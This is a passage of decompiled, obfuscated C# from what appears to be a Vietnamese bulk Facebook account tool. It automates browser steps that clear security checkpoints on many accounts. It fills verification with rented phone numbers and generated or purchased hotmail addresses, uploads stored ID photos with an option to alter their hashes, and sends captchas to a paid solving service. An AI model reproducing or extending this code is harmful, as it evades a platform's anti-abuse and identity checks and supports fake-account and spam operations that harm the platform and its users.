													if (a00DA00E.method_28("//*[@src=\"data:image/jpeg;base64,iVBORw0KGgoAAAANSUhEUgAAADAAAAAwCAMAAABg3Am1AAABRFBMVEVMaXH1Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz31Uz14AFLdAAAAa3RSTlMAGvn79wYIdxnannP+AfPeG9kYHQN0iOQLcvj9XUjt0zN7XMhrTPGzfRy1w3p+6HW4vWBBx/AsErf6Nhchxsux9JIwEVS738ChgkTpLzQVOR9DJAUprw9S/Jo9pEKFqeworo/2lM0NAmNhDj0sqqwAAAGFSURBVBgZ5cHFYttAFAXQa1uyJLPDzExlhiRlZgyW6f7/vi+yLI1mDONVFz0H/8itt1NLd8/B2kuHYvwsLL17zJDzCna+MLINK5+usOkRbFxmbHoA3S1SsYCu3ICK49vo5hRTdtHFtSWm5N6gswI1p9HR0xJPjI1mMqNjDC2ig/INhgYhBhmqv0Z7c2zog+hjQxFtjQyzIQ+RZ8OFZ2jnkJF+iH5GPqKN6w4jMxAzjIw/QWuf2TQJMcmm+2jpgLEJiAnG7qCFgWnGihBFxu7lYVpgYghiiIlZGC5NMVGAKDBRyUD3jYpliGUqHkBz8QMV8xDzVJSuIu0MVVWIKlXny1C9Z0oFosKUOSjyVabVgBrThkeQmKVmbXV1jZqHiNV2aOHrCzTt08oRIs9L1GQ93/ey1O0hVL5JnQfhUff9J078psGH8Gn4BfFji4YMhE/D1h8AmzR5EB5NmwACmrKe73tZmgIADnvgAKizB3UAG+zBBgB3ndbWXQh3JcjRQi5YcfF/+gsBl6nMu3wQUgAAAABJRU5ErkJggg==\"]/parent::*//*[contains(text(),\"24\")]") || a00DA00E.B2906888(".bl.bm").Contains("24"))
													{
														method_123(int_3, string_2 + GClass18.EB2AF72C("Fb block 24h!"));
														int num24 = method_19(a00DA00E, a00DA00E.method_5());
														A5325FBA(int_3, "cStatus282", "Phone (Block 24h)-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num24 == -1) ? "" : $"-{num24} ngày"), "status282");
														break;
													}
													if (a00DA00E.method_5().Contains("email") && !a00DA00E.method_28("[name=\"country_code\"]"))
													{
														if (GClass21.smethod_0("configCheckpoint").method_5("ckbAddMail"))
														{
															switch (num11)
															{
															case 0:
																lock (list_3)
																{
																	text17 = "";
																	while (text17 == "")
																	{
																		if (list_3.Count != 0)
																		{
																			int index = list_3.smethod_6();
																			string[] array = list_3[index].Split('|');
																			if (array.Length > 1)
																			{
																				text17 = array[0].ToLower().Trim();
																				text3 = array[1].Trim();
																			}
																			list_3.RemoveAt(index);
																			continue;
																		}
																		method_123(int_3, string_2 + GClass18.EB2AF72C("Unlock checkpoint fail (Hết hotmail)!"));
																		E638E032.smethod_4(E0B0C4B5: true);
																		goto IL_3186;
																	}
																}
																goto default;
															case 1:
																text17 = GClass6.smethod_65((from string_0 in Class21.smethod_2()
																	orderby Guid.NewGuid()
																	select string_0).First() + (from string_0 in Class21.smethod_4()
																	orderby Guid.NewGuid()
																	select string_0).First()).Replace(" ", "").ToLower() + GClass6.smethod_45(6) + Regex.Match(input, "@\\w+.\\w+").Value;
																goto default;
															case 2:
																text17 = F2AFC01F.smethod_10(text16);
																goto default;
															default:
																a00DA00E.method_40(1.0);
																a00DA00E.D4AB1315("[name=\"contact_point\"]", text17);
																a00DA00E.method_40(1.0);
																a00DA00E.F51C9FAA("[name=\"action_set_contact_point\"]");
																a00DA00E.method_40(2.0);
																break;
															}
															goto IL_2790;
														}
														if (E638E032.bool_0)
														{
															method_123(int_3, string_2 + GClass18.EB2AF72C("Fb yêu cầu Add mail!"));
															int num25 = method_19(a00DA00E, a00DA00E.method_5());
															A5325FBA(int_3, "cStatus282", "Email-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num25 == -1) ? "" : $"-{num25} ngày"), "status282");
															break;
														}
													}
													if (text17 != "")
													{
														A5325FBA(int_3, "cEmail", text17, "email");
														A5325FBA(int_3, "cPassMail", text3, "passmail");
														method_127(int_3, "cMailRecovery", "");
														text17 = "";
													}
													if (!GClass21.smethod_0("configCheckpoint").method_5("ckbPhone"))
													{
														method_123(int_3, string_2 + GClass18.EB2AF72C("Fb yêu cầu Add sđt!"));
														int num26 = method_19(a00DA00E, a00DA00E.method_5());
														A5325FBA(int_3, "cStatus282", "Phone-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num26 == -1) ? "" : $"-{num26} ngày"), "status282");
														break;
													}
													if (text12 != "")
													{
														a00DA00E.B33FF529(text12);
													}
													num9++;
													switch (num4)
													{
													case 37:
													{
														if (num9 <= 1)
														{
															text13 = A5382439;
															goto IL_1fab;
														}
														method_123(int_3, string_2 + GClass18.EB2AF72C("Không lấy được sđt!"));
														int num30 = method_19(a00DA00E, a00DA00E.method_5());
														A5325FBA(int_3, "cStatus282", "Phone-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num30 == -1) ? "" : $"-{num30} ngày"), "status282");
														goto end_IL_01c9;
													}
													case 50:
														if (num9 <= num10)
														{
															method_123(int_3, string_2 + GClass18.EB2AF72C("Đang lấy sđt..."));
															lock (FBA45F0A)
															{
																List<string> list4 = GClass21.smethod_0("configCheckpoint").method_3("txtSdt");
																if (list4.Count != 0)
																{
																	text13 = list4.First();
																	list4.Remove(text13);
																	GClass21.smethod_0("configCheckpoint").method_7("txtSdt", list4);
																	GClass21.smethod_0("configCheckpoint").method_9();
																	goto IL_1fab;
																}
																E638E032.smethod_4(E0B0C4B5: true);
																method_123(int_3, string_2 + GClass18.EB2AF72C("Hết sđt!"));
																int num28 = method_19(a00DA00E, a00DA00E.method_5());
																A5325FBA(int_3, "cStatus282", "Phone-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num28 == -1) ? "" : $"-{num28} ngày"), "status282");
															}
														}
														else
														{
															method_123(int_3, string_2 + GClass18.EB2AF72C("Không lấy được sđt!"));
															int num29 = method_19(a00DA00E, a00DA00E.method_5());
															A5325FBA(int_3, "cStatus282", "Phone-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num29 == -1) ? "" : $"-{num29} ngày"), "status282");
														}
														goto end_IL_01c9;
													default:
														{
															if (num9 <= num10)
															{
																if (text15 != "" || text14 != "")
																{
																	GClass2.CC1E26B5(num4, GClass21.smethod_0("configCheckpoint").method_1("txtApiPhone_" + num4), text15, text14);
																}
																method_123(int_3, string_2 + GClass18.EB2AF72C("Đang lấy sđt..."));
																text13 = GClass2.smethod_1(num4, GClass21.smethod_0("configCheckpoint").method_1("txtApiPhone_" + num4), GClass21.smethod_0("configCheckpoint").method_4("nudLimitTimeGetPhone"), GClass21.smethod_0("configCheckpoint").method_1("txtServiceId"), GClass21.smethod_0("configCheckpoint").method_1("txtCustom").Split('*')[0]);
																goto IL_1fab;
															}
															method_123(int_3, string_2 + GClass18.EB2AF72C("Không lấy được sđt!"));
															int num27 = method_19(a00DA00E, a00DA00E.method_5());
															A5325FBA(int_3, "cStatus282", "Phone-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num27 == -1) ? "" : $"-{num27} ngày"), "status282");
															goto end_IL_01c9;
														}
														IL_1fab:
														method_123(int_3, string_2 + "Get phone: " + text13);
														if (!(text13 != "|") || !(text13.Trim() != ""))
														{
															break;
														}
														if (text13.Split('|').Length > 1)
														{
															text14 = text13.Split('|')[0];
															text15 = text13.Split('|')[1];
														}
														else
														{
															text15 = text13;
														}
														if (new List<int>
														{
															1, 3, 4, 5, 6, 7, 10, 11, 12, 36,
															16, 41, 52, 53, 54, 59
														}.Contains(num4))
														{
															if (a00DA00E.method_28("[name=\"country_code\"]"))
															{
																a00DA00E.method_43("[name=\"country_code\"]", "US");
															}
															else if (!text15.StartsWith("+1"))
															{
																text15 = "+1" + text15;
															}
														}
														else if (new List<int> { 37 }.Contains(num4))
														{
															if (a00DA00E.method_28("[name=\"country_code\"]"))
															{
																string string_6 = "VN";
																if (text15.StartsWith("+855"))
																{
																	string_6 = a00DA00E.method_16("input=''; document.querySelectorAll('[name=\"country_code\"]>option').forEach(e => {if(e.innerText.includes('" + text15.Substring(0, 4) + "')) {input=e.value;return}}); return input").ToString();
																}
																else if (!text15.StartsWith("+84"))
																{
																	string_6 = a00DA00E.method_16("input=''; document.querySelectorAll('[name=\"country_code\"]>option').forEach(e => {if(e.innerText.includes('" + text15.Substring(0, 3) + "')) {input=e.value;return}}); return input").ToString();
																}
																a00DA00E.method_43("[name=\"country_code\"]", string_6);
															}
															else if (!text15.StartsWith("+"))
															{
																text15 = "+" + text15;
															}
														}
														else if (a00DA00E.method_28("[name=\"country_code\"]"))
														{
															string string_7 = "VN";
															if (text15.StartsWith("+84") || text15.StartsWith("0"))
															{
																string_7 = "VN";
															}
															else if (text15.StartsWith("+1"))
															{
																string_7 = "US";
															}
															else if (text15.StartsWith("+855"))
															{
																string_7 = "KH";
															}
															else if (text15.StartsWith("+95"))
															{
																string_7 = "MM";
															}
															else if (text15.StartsWith("+7"))
															{
																string_7 = "RU";
															}
															else if (text15.StartsWith("+"))
															{
																string_7 = a00DA00E.method_16("input=''; document.querySelectorAll('[name=\"country_code\"]>option').forEach(e => {if(e.innerText.includes('" + text15.Substring(0, 3) + "')) {input=e.value;return}}); return input").ToString();
															}
															a00DA00E.method_43("[name=\"country_code\"]", string_7);
														}
														else if (text15.StartsWith("84"))
														{
															text15 = "+" + text15;
														}
														else if (!text15.StartsWith("+") && !text15.StartsWith("+84"))
														{
															text15 = "+84" + text15;
														}
														list3.Clear();
														a00DA00E.method_40(1.0);
														a00DA00E.D4AB1315("[name=\"contact_point\"]", text15);
														a00DA00E.method_40(1.0);
														a00DA00E.F51C9FAA("[name=\"action_set_contact_point\"]");
														a00DA00E.method_40(2.0);
														for (int i = 0; i < 30; i++)
														{
															string text27 = a00DA00E.D817272A(0.0, new List<string> { "[name=\"code\"]", "[name=\"contact_point\"]" });
															if (text27 == "[name=\"code\"]" || (text27 == "[name=\"contact_point\"]" && a00DA00E.C1A4FA34(text27) == ""))
															{
																break;
															}
															a00DA00E.method_40(1.0);
														}
														continue;
													}
												}
											}
										}
										else
										{
											if (!(text21 == "[href=\"/\"]"))
											{
												goto IL_2605;
											}
											if (a00DA00E.method_28("//*[@aria-label=\"Upload image\"]/preceding-sibling::input[@type=\"file\"]"))
											{
												if (!GClass21.smethod_0("configCheckpoint").method_5("ckbImage"))
												{
													int num31 = method_19(a00DA00E, a00DA00E.method_5());
													method_123(int_3, string_2 + GClass18.EB2AF72C("Fb yêu cầu gửi ảnh!"));
													A5325FBA(int_3, "cStatus282", "Image-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num31 == -1) ? "" : $"-{num31} ngày"), "status282");
													break;
												}
												if (!method_145(int_3, string_2, a00DA00E, text))
												{
													break;
												}
											}
											else
											{
												if (a00DA00E.method_28("//*[contains(text(),\"you submitted an appeal\")]"))
												{
													method_123(int_3, string_2 + GClass18.EB2AF72C("Đợi xét duyệt!"));
													A5325FBA(int_3, "cStatus282", "Đợi xét duyệt (" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ")", "status282");
													method_134(int_3, 2);
													break;
												}
												if (a00DA00E.C3250D05() == num13)
												{
													method_123(int_3, string_2 + GClass18.EB2AF72C("Unlock 282 thất bại (something went wrong)!"));
													break;
												}
												a00DA00E.method_59(num13);
											}
										}
									}
									else
									{
										if (num15 <= 2761480088u)
										{
											if (num15 != 2617566843u)
											{
												if (num15 == 2761480088u && text21 == "[name=\"action_proceed\"]")
												{
													goto IL_24ca;
												}
											}
											else if (text21 == "[href^=\"/a/nux/wizard/nav.php\"]")
											{
												a00DA00E.F51C9FAA(text19);
												a00DA00E.method_40(2.0);
												goto IL_2790;
											}
											goto IL_2605;
										}
										if (num15 != 3453036191u)
										{
											if (num15 != 4271687527u || !(text21 == "[name=\"action_resend_code\"]"))
											{
												goto IL_2605;
											}
											if (text15 == "" && text17 == "")
											{
												a00DA00E.F51C9FAA("[name=\"action_unset_contact_point\"],[name=\"get_another_code\"]");
												a00DA00E.method_40(2.0);
											}
											else if (num7 >= num8)
											{
												string text28 = a00DA00E.D817272A(0.0, new List<string> { "[name=\"action_unset_contact_point\"]", "[name=\"get_another_code\"]" });
												if (text28 == "[name=\"action_unset_contact_point\"]")
												{
													num7 = 0;
												}
												a00DA00E.F51C9FAA(text28);
											}
											else
											{
												a00DA00E.F51C9FAA("[name=\"action_resend_code\"]");
											}
										}
										else
										{
											if (!(text21 == "[name=\"action_acknowledge_hacked_disabled_review\"]"))
											{
												goto IL_2605;
											}
											a00DA00E.F51C9FAA(text19);
										}
									}
									goto IL_2790;
								}
								method_123(int_3, string_2 + GClass18.EB2AF72C("Unlock 282 thất bại (Spam)!"));
								break;
							}
							method_123(int_3, string_2 + GClass18.EB2AF72C("Chrome bị đóng!"));
							break;
							IL_2790:
							if (Environment.TickCount - tickCount2 < num14)
							{
								a00DA00E.method_40(1.0);
								continue;
							}
							method_123(int_3, string_2 + GClass18.EB2AF72C("Unlock 282 thất bại (Timeout)!"));
							GClass6.smethod_56(a00DA00E, null, "Unlock 282");
							break;
							IL_24ca:
							if (a00DA00E.method_28("[name=\"action_use_different_phone\"]"))
							{
								text19 = "[name=\"action_use_different_phone\"]";
							}
							a00DA00E.F51C9FAA(text19);
							goto IL_2790;
							IL_2605:
							if (!a00DA00E.method_3())
							{
								if (a00DA00E.method_28("#unsupported-interstitial"))
								{
									num13 = 2;
									a00DA00E.method_59();
								}
								else
								{
									if (text18.Contains("Chúng tôi đã nhận được thông tin của bạn") || text18.Contains("bạn đã không tán thành với quyết định") || text18.Contains("bạn đã gửi đơn kháng nghị") || text18.Contains("chúng tôi chỉ cần hơn 1 ngày để xem xét thông tin của bạn") || text18.Contains("Đã yêu cầu xem xét") || text18.Contains("qV0ToI14MZv.png") || text18.Contains("tGIsE6jdnU6.png") || text18.Contains("bfCKqoUg0E4.png"))
									{
										method_123(int_3, string_2 + GClass18.EB2AF72C("Đợi xét duyệt!"));
										A5325FBA(int_3, "cStatus282", "Đợi xét duyệt (" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ")", "status282");
										method_134(int_3, 2);
										break;
									}
									if (a00DA00E.method_13().Contains("828281030927956"))
									{
										method_124(int_3, "Checkpoint: 956");
										method_123(int_3, string_2 + "Checkpoint 956!");
										method_134(int_3, 1);
										break;
									}
									if (a00DA00E.method_13().Contains("1501092823525282/submit/") && a00DA00E.method_28("[href=\"/\"]"))
									{
										if (num12 >= 5)
										{
											method_123(int_3, string_2 + GClass18.EB2AF72C("Unlock 282 thất bại (3)!"));
											GClass6.smethod_56(a00DA00E, null, "Unlock 282");
											break;
										}
										num12++;
										a00DA00E.method_40(2.0);
										a00DA00E.F51C9FAA("[href=\"/\"]");
										a00DA00E.method_40(2.0);
									}
									else
									{
										if (a00DA00E.method_121())
										{
											method_124(int_3, "Live");
											method_123(int_3, "Unlock checkpoint success!");
											method_134(int_3, 2);
											break;
										}
										if (a00DA00E.method_13().Contains("facebook.com/login/save-device/") && a00DA00E.method_28("[action^=\"/login/device-based/update-nonce/\"]"))
										{
											method_124(int_3, "Live");
											method_123(int_3, "Unlock checkpoint success!");
											method_134(int_3, 2);
											break;
										}
										if (a00DA00E.method_28("input[value=\"Tiếng Việt\"]"))
										{
											a00DA00E.F51C9FAA("input[value=\"Tiếng Việt\"]");
										}
									}
								}
								goto IL_2790;
							}
							method_123(int_3, string_2 + GClass18.EB2AF72C("Chrome bị đóng!"));
							break;
						}
						break;
						IL_08ee:
						string text29;
						if (!flag)
						{
							int num32 = GClass21.smethod_0("configInteractGeneral").method_4("typeLogin");
							switch (num32)
							{
							case 1:
								method_123(int_3, string_2 + GClass18.EB2AF72C("Đăng nhâ\u0323p bă\u0300ng email|pass..."));
								goto default;
							case 2:
							case 3:
								method_123(int_3, string_2 + GClass18.EB2AF72C("Đăng nhâ\u0323p bă\u0300ng cookie..."));
								goto default;
							case 0:
								method_123(int_3, string_2 + GClass18.EB2AF72C("Đăng nhâ\u0323p bă\u0300ng uid|pass..."));
								goto default;
							default:
							{
								text29 = a00DA00E.method_123(num32, text9);
								if (num32 != 3 || new List<string> { "1", "2", "8", "9" }.Contains(text29))
								{
									break;
								}
								num32 = 0;
								int num33 = 0;
								int num34 = 0;
								goto case 0;
							}
							}
							string text30 = text29;
							string text31 = text30;
							uint num15 = Class145.AE114F16(text31);
							if (num15 <= 890022063)
							{
								if (num15 <= 806133968)
								{
									if (num15 != 365759422)
									{
										if (num15 != 382537041)
										{
											if (num15 == 806133968 && text31 == "5")
											{
												method_123(int_3, string_2 + GClass18.EB2AF72C("Mật khẩu không đúng!"));
												method_124(int_3, "Changed pass");
												goto IL_0d26;
											}
										}
										else if (text31 == "-3")
										{
											a00DA00E.GEnum2_0 = GEnum2.A63A5505;
											break;
										}
									}
									else if (text31 == "-2")
									{
										a00DA00E.GEnum2_0 = GEnum2.const_1;
										goto IL_0d26;
									}
									goto IL_0d15;
								}
								if (num15 <= 856466825)
								{
									if (num15 != 822911587)
									{
										if (num15 != 856466825 || !(text31 == "6"))
										{
											goto IL_0d15;
										}
										method_123(int_3, string_2 + GClass18.EB2AF72C("Mã 2fa không đúng!"));
									}
									else
									{
										if (!(text31 == "4"))
										{
											goto IL_0d15;
										}
										method_123(int_3, string_2 + GClass18.EB2AF72C("Tài khoản không đúng!"));
									}
								}
								else if (num15 != 873244444)
								{
									if (num15 != 890022063 || !(text31 == "0"))
									{
										goto IL_0d15;
									}
									method_123(int_3, string_2 + GClass18.EB2AF72C("Đăng nhập thất bại!"));
								}
								else
								{
									if (!(text31 == "1"))
									{
										goto IL_0d15;
									}
									flag = true;
									a00DA00E.bool_8 = true;
								}
							}
							else if (num15 <= 1007465396)
							{
								if (num15 != 906799682)
								{
									if (num15 != 923577301)
									{
										if (num15 != 1007465396 || !(text31 == "9"))
										{
											goto IL_0d15;
										}
										method_123(int_3, string_2 + GClass18.EB2AF72C("Fb Block!"));
									}
									else
									{
										if (!(text31 == "2"))
										{
											goto IL_0d15;
										}
										a00DA00E.GEnum2_0 = GEnum2.E0B2481F;
										method_124(int_3, GClass18.EB2AF72C("Checkpoint"));
										num = 2;
									}
								}
								else
								{
									if (!(text31 == "3"))
									{
										goto IL_0d15;
									}
									method_123(int_3, string_2 + GClass18.EB2AF72C("Không có 2fa!"));
								}
							}
							else if (num15 <= 1314221109)
							{
								if (num15 != 1024243015)
								{
									if (num15 != 1314221109 || !(text31 == "captcha"))
									{
										goto IL_0d15;
									}
									method_123(int_3, string_2 + GClass18.EB2AF72C("Captcha!"));
								}
								else
								{
									if (!(text31 == "8"))
									{
										goto IL_0d15;
									}
									method_123(int_3, string_2 + GClass18.EB2AF72C("Novery!"));
								}
							}
							else if (num15 != 2166136261u)
							{
								if (num15 != 2364708844u || !(text31 == "21"))
								{
									goto IL_0d15;
								}
								method_123(int_3, string_2 + "Checkpoint: login - block");
								method_124(int_3, "Checkpoint: login - block");
							}
							else
							{
								if (text31 == null || text31.Length != 0)
								{
									goto IL_0d15;
								}
								if (a00DA00E.method_3())
								{
									a00DA00E.GEnum2_0 = GEnum2.const_1;
								}
							}
						}
						goto IL_0d26;
						IL_0d15:
						method_123(int_3, string_2 + text29);
						goto IL_0d26;
						IL_0d26:
						if (flag)
						{
							method_124(int_3, "Live");
							method_123(int_3, "Đăng nhập thành công!");
						}
						goto IL_0d42;
					}
				}
				end_IL_01c9:;
			}
			catch (Exception ex)
			{
				if (ex.ToString().Contains("Thread was being aborted."))
				{
					try
					{
						method_49(int_3, string_2, a00DA00E);
						E1B4BF87(EAAA, class10_, gclass4_, AB38119B);
					}
					catch (Exception)
					{
					}
				}
				else
				{
					method_123(int_3, string_2 + GClass18.EB2AF72C("Lô\u0303i không xa\u0301c đi\u0323nh!"));
					GClass6.smethod_56(a00DA00E, ex);
				}
			}
		}
		goto IL_3186;
		IL_3186:
		if (GClass21.smethod_0("configCheckpoint").method_5("ckbDoiNgonNguSauKhiUnlock"))
		{
			a00DA00E.B33FF529(GClass21.smethod_0("configCheckpoint").method_1("cbbLanguageSauKhiUnlock"));
		}
		try
		{
			a00DA00E.method_31();
			if (GClass21.smethod_0("configGeneral").method_5("ckbAddChromeIntoForm"))
			{
				fViewChrome.A43A6387.CE1BB2BA(a00DA00E.int_0);
			}
		}
		catch
		{
		}
		E1B4BF87(EAAA, class10_, gclass4_, AB38119B);
	}

	private string method_144(string string_2)
	{
		string text = "";
		if (GClass21.smethod_0("configCheckpoint").method_5("ckbBackupAnh"))
		{
			text = GClass23.smethod_0() + "\\Image282\\" + string_2 + ".png";
			if (!File.Exists(text))
			{
				text = GClass23.smethod_0() + "\\Image282\\" + string_2 + ".jpg";
			}
			if (!File.Exists(text))
			{
				text = "";
			}
		}
		if (text == "")
		{
			text = method_141(string_2);
			if (text != "" && GClass21.smethod_0("configCheckpoint").method_5("ckbBackupAnh"))
			{
				GClass6.smethod_70(text, GClass23.smethod_0() + "\\Image282\\" + string_2 + ".png", B9AADAB8: true);
			}
		}
		if (text.Trim() == "" || !File.Exists(text))
		{
			return "";
		}
		if (GClass21.smethod_0("configCheckpoint").method_5("ckbChangeMD5"))
		{
			GClass6.EC99600B(text);
		}
		return text;
	}

	private bool method_145(int int_3, string string_2, A00DA00E CDB74DA6, string F1AAD1A4)
	{
		if (CDB74DA6.C3250D05() != 1 && CDB74DA6.B33FF529("vi_VN") == 1)
		{
			CDB74DA6.F49F5326();
		}
		method_123(int_3, string_2 + GClass18.EB2AF72C("Đang gửi ảnh..."));
		if (!CDB74DA6.method_28("[type=\"file\"]", 15.0))
		{
			return false;
		}
		string text = method_144(F1AAD1A4);
		if (text == "")
		{
			method_123(int_3, string_2 + GClass18.EB2AF72C("Không tìm thấy ảnh!"));
			int num = method_19(CDB74DA6, CDB74DA6.method_5());
			A5325FBA(int_3, "cStatus282", "Image-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num == -1) ? "" : $"-{num} ngày"), "status282");
			return false;
		}
		CDB74DA6.DF8C060A("[type=\"file\"]", text);
		CDB74DA6.method_40(1.0);
		if (CDB74DA6.C3250D05() == 1)
		{
			CDB74DA6.D38FD12D("[aria-label=\"Continue\"][aria-disabled=\"true\"]", 60);
			CDB74DA6.F51C9FAA("[aria-label=\"Continue\"]");
			CDB74DA6.method_40(2.0);
			CDB74DA6.D38FD12D("[aria-label=\"Continue\"][aria-disabled=\"true\"]", 60);
		}
		else
		{
			CDB74DA6.F51C9FAA("[name=\"action_upload_image\"]");
			CDB74DA6.method_40(2.0);
		}
		if (!text.Contains("Image282\\" + F1AAD1A4 + ".png"))
		{
			GClass6.smethod_66(text);
		}
		return true;
	}

	private string A6A319B2(string string_2, string string_3)
	{
		string result = "";
		try
		{
			xNet.HttpRequest httpRequest = new xNet.HttpRequest();
			httpRequest.KeepAlive = true;
			httpRequest.Cookies = new CookieDictionary();
			httpRequest.AddHeader(HttpHeader.Accept, "application/json, text/javascript, */*; q=0.01");
			httpRequest.AddHeader(HttpHeader.AcceptLanguage, "en-US,en;q=0.5");
			httpRequest.UserAgent = Http.ChromeUserAgent();
			string text = GClass6.A9AC3093("ew0KICAgICJjbGllbnRLZXkiOiAieHh4eHh4eHh4IiwNCiAgICAidGFzayI6IHsNCiAgICAgICAgInR5cGUiOiAiSW1hZ2VUb1RleHRUYXNrIiwNCiAgICAgICAgImJvZHkiOiAienp6enp6enp6eiIsDQogICAgICAgICJzdWJUeXBlIjogIkZBQ0VCT09LIg0KICAgIH0NCn0=");
			text = text.Replace("xxxxxxxxx", string_2);
			text = text.Replace("zzzzzzzzzz", string_3);
			string text2 = httpRequest.Post("https://api.anycaptcha.com/createTask", text, "application/json").ToString();
			if (!text2.Contains("\"errorId\":0"))
			{
				return result;
			}
			string value = Regex.Match(text2, "taskId\":(.*?)}").Groups[1].Value;
			string text3 = GClass6.A9AC3093("ewogICAgImNsaWVudEtleSI6Inl5eXl5eXl5eSIsCiAgICAidGFza0lkIjogeHh4Cn0=");
			text3 = text3.Replace("yyyyyyyyy", string_2);
			text3 = text3.Replace("xxx", value);
			Thread.Sleep(1000);
			for (int i = 0; i < 62; i++)
			{
				text2 = httpRequest.Post("https://api.anycaptcha.com/getTaskResult", text3, "application/json").ToString();
				if (!text2.Contains("processing"))
				{
					break;
				}
				Thread.Sleep(1000);
				if (i > 60)
				{
					Console.WriteLine("Time out!!!");
					return result;
				}
			}
			string value2 = Regex.Match(text2, "text\":\"(.*?)\"").Groups[1].Value;
			result = value2;
		}
		catch
		{
		}
		return result;
	}

	public static byte[] smethod_0(Bitmap bitmap_2)
	{
		using MemoryStream memoryStream = new MemoryStream();
		bitmap_2.Save(memoryStream, ImageFormat.Png);
		return memoryStream.ToArray();
	}

	private void C2BE6EB3(object sender, EventArgs e)
	{
		lblCountHighline.Text = E2353C8F.SelectedRows.Count.ToString();
	}

	private void E2353C8F_CellClick(object sender, DataGridViewCellEventArgs e)
	{
		if (e.ColumnIndex == 0 && e.RowIndex > -1)
		{
			try
			{
				E2353C8F.CurrentRow.Cells["cChose"].Value = !Convert.ToBoolean(E2353C8F.CurrentRow.Cells["cChose"].Value);
				A02EB78D();
			}
			catch
			{
			}
		}
	}

	private void AF8083A1(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fGiaiPhongDungLuong());
	}

	private void toolStripMenuItem_21_Click(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fGiaiPhongDungLuong(F821A8BB: true));
	}

	private void toolStripMenuItem_31_Click(object sender, EventArgs e)
	{
		for (int i = 0; i < E2353C8F.RowCount; i++)
		{
			if (Convert.ToBoolean(E2353C8F.Rows[i].Cells["cChose"].Value))
			{
				E2353C8F.Rows.RemoveAt(i--);
			}
		}
		B9870520();
		method_107();
		A02EB78D(0);
	}

	private void E8BD0380_Click(object sender, EventArgs e)
	{
		FF8E3214("Email|Mail khôi phục");
	}

	private void C5145F82(object sender, EventArgs e)
	{
		BF159C3C("cEmail|cPassMail|cMailRecovery");
	}

	private void BC3E822F(object sender, EventArgs e)
	{
		FF8E3214("Mail khôi phục");
	}

	private void FAA31236(object sender, EventArgs e)
	{
		FF8E3214("Phone");
	}

	private void C994F02F_KeyDown(object sender, KeyEventArgs e)
	{
		if (e.KeyCode == Keys.Return)
		{
			EA280D88(null, null);
		}
	}

	public void method_146(int int_3)
	{
		try
		{
			statusStrip1.Invoke((MethodInvoker)delegate
			{
				C6021589.Text = int_3.ToString();
			});
		}
		catch
		{
		}
	}

	private void E99AD49E(object sender, EventArgs e)
	{
		List<string> list = new List<string>();
		List<string> list2 = new List<string>();
		int num = 0;
		for (int i = 0; i < E2353C8F.RowCount; i++)
		{
			if (!Convert.ToBoolean(E2353C8F.Rows[i].Cells["cChose"].Value))
			{
				continue;
			}
			try
			{
				string item = method_132(i, "cUid");
				if (list2.Contains(item))
				{
					list.Add(E2353C8F.Rows[i].Cells["cId"].Value.ToString());
					E2353C8F.Rows.RemoveAt(i);
					i--;
					num++;
				}
				else
				{
					list2.Add(item);
				}
			}
			catch
			{
			}
		}
		C68154AC.smethod_14(list);
		B9870520();
		method_107();
		A02EB78D();
		GClass24.A83252B5($"Đã loại bỏ {num} tài khoản bị trùng!");
	}

	private void FF045794(object sender, EventArgs e)
	{
		CE2FE606(5);
	}

	private void toolStripMenuItem_26_Click(object sender, EventArgs e)
	{
		CE2FE606(5, bool_6: true);
	}

	private void BC818AB9(object sender, EventArgs e)
	{
		fLocTheoDanhSachUid fLocTheoDanhSachUid2 = new fLocTheoDanhSachUid();
		GClass6.smethod_29(fLocTheoDanhSachUid2);
		List<string> list = GClass6.FF1E10BB(fLocTheoDanhSachUid2.list_0);
		if (list.Count <= 0)
		{
			return;
		}
		if (list[0].StartsWith("@"))
		{
			for (int i = 0; i < E2353C8F.RowCount; i++)
			{
				string text = method_132(i, "cEmail");
				if (text != "" && text.Contains("@"))
				{
					text = text.Substring(text.IndexOf('@'));
					method_127(i, "cChose", list.Contains(text));
				}
			}
		}
		else
		{
			for (int j = 0; j < E2353C8F.RowCount; j++)
			{
				string item = method_132(j, "cUid");
				string item2 = method_132(j, "cEmail");
				method_127(j, "cChose", list.Contains(item) || list.Contains(item2));
			}
		}
		A02EB78D();
	}

	private void D7361528_DoubleClick(object sender, EventArgs e)
	{
		this.B0B068A6();
	}

	private void F909CB98(object sender, EventArgs e)
	{
		if (picLanguage.Image == bitmap_0)
		{
			picLanguage.Image = bitmap_1;
			E638E032.smethod_0();
			GClass24.A83252B5("Vui lòng mở lại phần mềm để cập nhật ngôn ngữ!");
		}
		else
		{
			picLanguage.Image = bitmap_0;
			E638E032.smethod_0("EN");
		}
		B4172B91();
	}

	private void E2929D00(object sender, EventArgs e)
	{
		if (method_120())
		{
			fCauHinhHotmail fCauHinhHotmail2 = new fCauHinhHotmail("LoginHotmail");
			GClass6.smethod_29(fCauHinhHotmail2);
